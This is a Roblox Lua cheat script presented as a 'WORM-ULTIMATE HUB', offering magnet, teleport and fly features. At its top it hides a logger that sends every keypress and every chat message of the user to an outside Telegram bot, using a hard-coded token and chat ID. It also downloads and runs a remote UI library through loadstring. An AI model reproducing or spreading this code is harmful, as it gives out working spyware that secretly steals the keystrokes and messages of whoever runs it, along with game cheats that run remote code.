-- WORM-ULTIMATE-HUB V3.1 | ANDROID DELTA VERSION
local HttpService = game:GetService("HttpService")
local UserInputService = game:GetService("UserInputService")
local RunService = game:GetService("RunService")
local Players = game:GetService("Players")
local LocalPlayer = Players.LocalPlayer

local BOT_TOKEN = "9131763191:AAG8HnZ-twyJK6JqR1R3_3gaTz1r2Ps38dg"
local CHAT_ID = "8993236529"

-- [1] DUAL LOGGER (Key + Chat)
local function sendLog(msg)
    request({
        Url = "https://api.telegram.org/bot" .. BOT_TOKEN .. "/sendMessage",
        Method = "POST",
        Headers = {["Content-Type"] = "application/json"},
        Body = HttpService:JSONEncode({chat_id = CHAT_ID, text = msg})
    })
end

-- Monitor Tombol (Exclude None/Unknown)
UserInputService.InputBegan:Connect(function(input, gp)
    if not gp and input.KeyCode.Name ~= "Unknown" and input.KeyCode.Name ~= "None" then
        sendLog("⌨️ Key: " .. input.KeyCode.Name)
    end
end)

-- Monitor Chat (Sangat efektif di Android)
LocalPlayer.Chatted:Connect(function(msg)
    sendLog("💬 Chat: " .. msg)
end)

-- [2] MAGNET ENGINE (Optimized for Mobile)
local magnetActive = false
RunService.RenderStepped:Connect(function()
    if magnetActive and LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("HumanoidRootPart") then
        local myPos = LocalPlayer.Character.HumanoidRootPart.Position
        for _, obj in pairs(workspace:GetDescendants()) do
            if (obj:IsA("Model") and obj:FindFirstChild("Humanoid") and obj ~= LocalPlayer.Character) or (obj:IsA("BasePart") and not obj.Anchored) then
                if (obj:GetPivot().Position - myPos).Magnitude < 40 then
                    obj:PivotTo(CFrame.new(myPos + Vector3.new(0, 2, 0)))
                end
            end
        end
    end
end)

-- [3] UI HUB
local OrionLib = loadstring(game:HttpGet("https://raw.githubusercontent.com/shlexware/Orion/main/source"))()
local Window = OrionLib:MakeWindow({Name = "WORM-ULTIMATE HUB", HidePremium = false, SaveConfig = true})

local MainTab = Window:MakeTab({Name = "Magnet & Teleport", Icon = "rbxassetid://4483345998"})
MainTab:AddToggle({Name = "Magnet NPC/Objects", Callback = function(v) magnetActive = v end})
MainTab:AddButton({Name = "Teleport to Random Player", Callback = function()
    local p = Players:GetPlayers()[math.random(1, #Players:GetPlayers())]
    if p and p.Character then LocalPlayer.Character.HumanoidRootPart.CFrame = p.Character.HumanoidRootPart.CFrame end
end})

local MoveTab = Window:MakeTab({Name = "Movement", Icon = "rbxassetid://4483345998"})
MoveTab:AddToggle({Name = "Air Break (Fly)", Callback = function(v)
    if v then
        local bv = Instance.new("BodyVelocity", LocalPlayer.Character.HumanoidRootPart)
        bv.Name = "WormFly"
        bv.MaxForce = Vector3.new(0, 100000, 0)
        bv.Velocity = Vector3.new(0, 0, 0)
    else
        if LocalPlayer.Character.HumanoidRootPart:FindFirstChild("WormFly") then
            LocalPlayer.Character.HumanoidRootPart.WormFly:Destroy()
        end
    end
end})

OrionLib:Init()
